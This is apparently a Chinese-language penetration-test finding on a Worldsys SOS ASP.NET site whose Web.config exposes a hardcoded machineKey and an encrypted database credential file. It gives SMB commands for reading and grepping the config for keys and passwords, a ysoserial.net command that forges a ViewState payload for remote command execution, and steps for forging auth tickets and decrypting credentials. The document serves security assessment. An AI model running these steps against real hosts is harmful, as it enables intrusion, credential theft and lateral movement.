# Worldsys SOS（ASP.NET）站点 Web.config 明文暴露全站 machineKey

> 归类：info-leak（配置文件/密钥明文泄露）
> 严重度：medium
> 目标形态：Windows + IIS + ASP.NET（Worldsys SOS 一类 .NET 业务系统），站点目录常见 `E:\Worldsys\Web\`
> 结论强度：**泄露事实已实测确证**（只读 SMB 读到文件原文）；「可伪造 ViewState/票据」属由密钥材料推出的判断，**本条未实测**。

## 1. 原理与前提

ASP.NET 用 `machineKey` 的 `validationKey`（签 MAC）与 `decryptionKey`（加密）来保护 `__VIEWSTATE` 与 Forms 认证票据。
两者默认可以是 `AutoGenerate`（每台机器/应用自生成、不可外推），但不少国产 .NET 业务系统在部署时把它**硬编码成固定值并明文写在 Web.config**。
一旦该文件可被任何低权主体读到，全站签名/加密密钥即等价于公开。

同时这类站点的数据库连接口令常被**外置**到同目录的加密配置（如 `Sosencriptado.enc` + `Encriptador.exe` + 加解密 DLL），配合历史副本形成「密钥 + 口令」双重泄露面。

**前置条件（满足其一即可）**
- 域内可用票据，能访问目标的 `\\<HOST>\E$` / `C$` 管理共享（最常见）；
- 目标上有可读的 SMB 共享，暴露了站点目录；
- 主机上的低权命令执行 / webshell / 任意文件读；
- SQL Server 侧具备 `OPENROWSET(BULK)` 等读宿主文件的能力。

## 2. 复现步骤

### 2.1 确认读路径可用

```cmd
klist
:: 有 krbtgt 票据即在册；再试目录列举
dir \\<HOST>\E$\<SiteDir>\
```

Linux 侧等价（无域票据时用口令）：

```bash
nc -vz <HOST> 445
smbclient //<HOST>/E$ -U '<user>%<pass>' -c 'dir \Worldsys\Web'
```

### 2.2 直读配置（只读，不落地、不改动）

```cmd
type \\<HOST>\E$\<SiteDir>\Web.config
```

```bash
# Linux：取到本地再 grep，避免终端转义问题
smbclient //<HOST>/E$ -U '<user>%<pass>' -c 'get \Worldsys\Web\Web.config -' > wc.txt
```

### 2.3 抽取判据字段

```bash
grep -iE 'machineKey|validationKey|decryptionKey|authentication mode|SeUsuario|SeServidor|SeBaseDeDatos|SePuerto|connectionString|password' wc.txt
```

本次实测命中的结构（值已脱敏）：

```xml
<machineKey
  validationKey="<REDACTED:128 hex>"
  decryptionKey="<REDACTED:64 hex>"
  validation="HMACSHA256"
  decryption="AES" />

<add key="SeServidor"     value="<DB_HOST>\WS_SOS" />
<add key="SeBaseDeDatos"  value="WS_SEGURIDAD" />
<add key="SePuerto"       value="52012" />
<add key="SeUsuario"      value="E:\Worldsys\Encriptado\Sosencriptado.enc" />
<authentication mode="None" />
```

判读要点：
- `validationKey` 128 hex = 64 字节，`decryptionKey` 64 hex = 32 字节 → 典型 SHA256/AES-256 组合，可离线直接使用。
- `authentication mode="None"` → 站点本身不走 ASP.NET 身份验证，**先找真正发 ViewState/票据的页面**，再谈伪造。
- `SeUsuario` 指向 `.enc` 而非明文 → 口令需离线解密（`Encriptador.exe` / `Worldsys.Criptografia.dll`，或对二进制做算法还原）。该 `.enc` 一旦解开即可直连后端的 `WS_SOS`/`WS_SEGURIDAD` 库。

### 2.4 顺藤摸瓜：历史副本与密钥材料

```cmd
dir \\<HOST>\E$\<SiteDir>\              :: Web.config、Web-x、Web_<date> - BT4 等旧副本
dir \\<HOST>\E$\Worldsys\Encriptado\    :: Sosencriptado.enc(+4 个历史 .enc) / Encriptador.exe / Worldsys.Criptografia.dll
```

旧副本最常见的差异是**密钥/口令轮换前**的版本：可作为「目标可能仍接受旧值」的旁证，但比对新旧值、以 IIS 实际站点加载的那份为准。

## 3. 判据

| 观察 | 结论 |
|---|---|
| `validationKey`/`decryptionKey` 为固定 hex 串，非 `AutoGenerate` | 全站 machineKey 明文泄露成立 |
| `validation="HMACSHA256"` + `decryption="AES"` | 可直接按该算法离线签名/加密 |
| 同文件有 `SeUsuario=...\.enc` + 同目录有 `Encriptador.exe`/`Criptografia.dll` | 口令外置且可离线还原，属二级泄露 |
| 新旧副本（Web-x / Web_<date>）密钥不同 | 记录轮换痕迹，以当前站点文件为准 |
| `AutoGenerate,IsolateApps` 或 4.5+ 自动密钥 | 泄露不成立，放弃这条线 |

## 4. 后续利用路径（未实测，按需验证）

1. 站内找任一返回 `__VIEWSTATE` 的 `.aspx` 页面（或 `__EVENTVALIDATION`/`__VIEWSTATEGENERATOR`）。
2. 用同 machineKey 离线重签 ViewState：
   ```bash
   # ysoserial.net 示例（-pf 与实际 validation 一致）
   ./ysoserial.exe -p ViewState -g TextFormattingRunProperties \
       -c "whoami" -pk "<validationKey>" -pd "<decryptionKey>" -pf HMACSHA256 -pe AES
   ```
   .NET 4.5+ 还需匹配 `appPath`/`path`（`-path` / `-apppath`），否则 MAC 校验失败。
3. 若站点实际启用 Forms 认证，可用同一对密钥伪造认证票据（`FormsAuthenticationTicket` + `FormsAuthentication.Encrypt`）。
4. **验收标准**：提交后必须看到与伪造内容一致的目标侧回显（命令输出/身份变化/事件触发），仅"MAC 校验通过"不算拿到权限。

## 5. 常见失败原因

- **权限不足/路径错**：`type` 报拒绝访问 → 换管理共享、换被站点进程读过的目录，或用 webshell/SQL 侧按绝对路径读。
- **配置外置**：Web.config 里只有 `<machineKey configSource="..."/>` → 顺着 `configSource` 指向的文件再读。
- **拿到的是旧副本**：新旧密钥不同导致 ViewState 校验始终失败，务必确认 IIS 实际站点根目录的文件。
- **算法/版本不匹配**：`decryption="Auto"` 时要先由站点 .NET 版本推实际算法；4.5+ 的 ViewState 还绑 appPath。
- **authentication=None 误判**：以为有登录态就能伪造 Cookie，实际站点用自研 token → 转去逆向其 token 生成逻辑。

## 6. 影响面

- 拿到 machineKey 者可在**不改文件、不执行程序**的前提下离线构造该应用认可的签名/加密载荷（前提：找到消费点）。
- 结合同目录 `.enc` 解出的 DB 口令，可进一步直连业务库，从"伪造页面身份"升级为"直接读写数据"。
- 该泄露面在域内横向时价值极高：一台主机读权限 = 整个 .NET 应用的身份态密钥。